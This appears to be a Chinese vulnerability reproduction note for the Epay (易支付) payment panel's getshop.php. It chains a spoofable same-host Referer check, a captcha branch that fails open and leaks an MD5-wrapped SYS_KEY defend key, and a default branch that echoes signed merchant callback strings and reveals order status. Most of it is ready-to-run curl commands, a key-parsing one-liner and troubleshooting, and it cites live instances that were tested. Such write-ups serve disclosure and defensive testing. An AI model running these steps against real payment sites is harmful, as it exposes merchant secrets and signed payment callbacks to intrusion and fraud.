# 易支付 getshop.php：可伪造 Referer 门 + captcha_verify fail-open 回吐 defend key + default 分支回显带签名回调串

> **证据等级先写明**：本条为**源码级确证**（离线源码树逐行判读），线上发包校准尚未完成。凡涉及具体响应文案/体积的步骤均按源码推导，复测时以目标实际回包为准。同族 `act=captcha_verify` 的线上 fail-open 已在 pay.bei-bei.shop / pay.bei-bei.com 两实例实测（kb#28104），可作行为对照。

## 0. 一句话结论

`getshop.php` 置 `$nosession=true`，唯一门是 `checkRefererHost()`——该函数只比较 `HTTP_REFERER` 的 host 与 `HTTP_HOST` 字符串全等，不绑 token/会话/IP，自带同域 Referer 即过。过门后：

1. `act=captcha_verify` 在 `verify_captcha4()` 返回非 true 时只 `echo` 一句 JSON，**没有 `exit`**，继续执行 `$key = time().getDefendKey($pid,$trade_no).rand(111111,999999)` 并 JSON 下发；`getDefendKey()=md5(SYS_KEY.$pid.'_'.$trade_no.SYS_KEY)`，而 `Pay.php` 正用 `substr(该值,10,32)` 做校验——等于把 SYS_KEY 的 MD5 包裹值交给匿名者做离线字典校验。
2. `default` 分支按 `trade_no` 单键 `SELECT * FROM pre_order`，`status>=1` 时调 `creat_callback($row)`，把含 `pid/out_trade_no/money/type/name/param` 与**商户 key 参与的 MD5 sign** 的完整回调串放进 `backurl` 回显；`status==2` 则改指 `/payerr.html`——同时构成 `pre_order` 三态 oracle（已支付 / 已退款 / 未付款或不存在）。

## 1. 前置条件

- 目标为彩虹易支付（epay）系 PHP 面板，`/getshop.php` 可达。
- 零账号 / 零 Cookie / 零 Authorization。
- **必须自带与被测 Host 同名的 Referer**：`Referer: https://<被测Host>/任意路径`（只比 host，内容/路径/协议不校验；含 www 与端口的差异必须逐字一致）。
- 一个已知存在的 `pid`（如 1000/1001；可用 `/api.php` 的商户存在性 oracle 标定）与任意 `trade_no` 字符串（`captcha_verify` 分支不要求真实单）。
- 通道：`curl -sk --noproxy '*'` 直连（走代理会 TLS EOF/改写响应 → 假阴性）；串行 ≥2s。

## 2. 复现步骤

### 2.1 负控：无 Referer

```bash
H='https://<pay-host>'; UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS -k --noproxy '*' -A "$UA" -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/getshop.php?act=captcha_verify&pid=1000&trade_no=BB20261112070444CCC4675E"
```

期望 `200 / 12B / {"code":403}`。

### 2.2 负控：异域 Referer

```bash
curl -sS -k --noproxy '*' -A "$UA" -H 'Referer: https://evil.example/x' \
  -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/getshop.php?act=captcha_verify&pid=1000&trade_no=BB20261112070444CCC4675E"
```

期望同为 `200 / 12B / {"code":403}` → 排除「有 Referer 即放行」，坐实是按 host 字符串比对。

### 2.3 正控：同域 Referer 触发 fail-open（defend key 泄露）

源码只读 `$_POST`，参数放 body 最稳（部分实例 GET query 亦命中）：

```bash
curl -sS -k --noproxy '*' -A "$UA" \
  -H "Referer: $H/user/login.php" -H "Origin: $H" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'pid=1000&trade_no=BB20261112070444CCC4675E' \
  -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/getshop.php?act=captcha_verify"
```

命中特征：`200` 且 body 是**两段拼接 JSON**（不是合法单 JSON）：

```
{"code":-1,"msg":"验证失败，请重新验证"}{"code":0,"key":"<10位time><32位md5><6位rand>"}
```

出现**第二个 JSON 对象**本身就是「失败分支 echo 后缺 exit」的直接证据。`key` 长度 48：10 位 `time()` + 32 位 `md5(SYS_KEY.pid_trade_no.SYS_KEY)` + 6 位 `rand()`。中间 32 位在 `pid/trade_no` 固定时**跨请求恒定**，换参数严格变化——可据此确认派生关系。

解析：

```bash
python3 -c "import re,sys;b=sys.stdin.buffer.read();m=re.search(rb'\"key\":\"(\d{10})([0-9a-f]{32})',b);print(m.group(1).decode(),m.group(2).decode() if m else 'NO-KEY')"
```

### 2.4 default 分支：按 trade_no 读单并回显回调串

```bash
curl -sS -k --noproxy '*' -A "$UA" -H "Referer: $H/" \
  "$H/getshop.php?trade_no=<真实或伪单号>"
```

源码行为（按 `pre_order.status` 分档）：

| 库内状态 | 源码分支 | 响应特征 |
|---|---|---|
| status >= 1（已支付） | `creat_callback($row)` → `$url['return']` | JSON 含 `code`/`msg`/`backurl`；`backurl` 为完整查询串，含 `pid`、`out_trade_no`、`money`、`type`、`name`、`param` 与**商户 key 参与的 MD5 `sign`** |
| status == 2（已退款） | 改指 `/payerr.html` | `backurl` 为 `/payerr.html` |
| status == 0 / 单号不存在 | 未付款分支 | `{"code":-1,"msg":"未付款"}`（按源码文案） |

三档文案/`backurl` 结构不同 → 构成 `pre_order` 三态 oracle。

## 3. 源码判据（同版本树，行号可复核）

`getshop.php` L1-45：

```php
if(!checkRefererHost())exit('{"code":403}');
...
case 'captcha_verify':
    ...
    $captcha_result = verify_captcha4();
    if($captcha_result !== true){
        echo json_encode(['code'=>-1, 'msg'=>'验证失败，请重新验证']);
        // 注意：此处没有 exit / die
    }
    $key = time().getDefendKey($pid, $trade_no).rand(111111,999999);
    echo json_encode(['code'=>0, 'key'=>$key]);
...
default:
    $row=$DB->getRow("SELECT * FROM pre_order WHERE trade_no='{$trade_no}' limit 1");
    ...
    $url=creat_callback($row);
    $jumpurl = $url['return'];
```

- `includes/functions.php:920-926` → `return $url_arr['host'] === $http_host;`（checkRefererHost）
- `includes/functions.php:1166-1168` → `return md5(SYS_KEY.$pid.'_'.$trade_no.SYS_KEY);`（getDefendKey）
- `includes/lib/api/Pay.php:130-133` → `$defend_key = getDefendKey($pid, $out_trade_no); if(empty($defend_result) || $defend_key !== substr($defend_result,10,32)) showPayVerifyPage(...);`

## 4. 判据汇总

1. 无 Referer / 异域 Referer → 12B `{"code":403}`；
2. 同域 Referer + POST → 两段拼接 JSON，第二段含 `"code":0,"key":"<10位time><32位md5><6位rand>"`；
3. 32 位 md5 段在 `pid/trade_no` 固定时跨请求恒定，换参数严格变化；
4. `default` 分支三态可分：已支付 → 带 `sign` 的完整回调串；已退款 → `/payerr.html`；未付款/不存在 → `{"code":-1,"msg":"未付款"}`。

## 5. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| 只有 12B 403 | 没带 Referer；或 Referer 的 host 与 `HTTP_HOST` 不一致（www、端口、大小写都会导致不等） |
| 只有第一段 JSON | 该实例已补 `exit`（已修复）；换实例或改用 `default` 分支 |
| 参数在 query 不生效 | 源码只读 `$_POST`；改 body 提交 |
| `key` 长度不是 10+32+6 | 结构变了；用正则容错解析，但必须确认 md5 段稳定 |
| 32 位每次都变 | `pid`/`trade_no` 传错，或该实例 SYS_KEY 每请求变化；核对参数 |
| 走了代理后 000/假 403 | 必须 `--noproxy '*'` 直连重放 |

## 6. 边界

- **已确证（源码）**：`checkRefererHost` 的实现与绕过条件、`captcha_verify` 失败分支缺 `exit` 导致 defend key 继续下发、`getDefendKey` 公式与 `substr(...,10,32)` 比对逻辑、`default` 分支按 trade_no 单键读 `pre_order` 并 `creat_callback` 回显。
- **未证（需线上校准）**：`default` 分支在具体实例上的实际响应文案/`backurl` 字段形态；`pre_order` 三态的真实分档。
- **未证（推断）**：把返回的 `key` 作为 `__defend` 提交能否真正跳过 pay_verify 滑块并推进支付——两轮验证均未做运行时绕过，不得在报告中写成已绕过。
- 本文件 `trade_no` 的 SQL 注入面：同族 `cashier.php / submit2.php / getshop.php` 已由 kb#28181 判阴（`daddslashes` 生效），不要重复花预算。
- 同文件的 `act=captcha_verify` 线上 fail-open 与双域同 SYS_KEY 实证见 kb#28104；`getshop.php` 的 Referer-only 门控另见 kb#27951。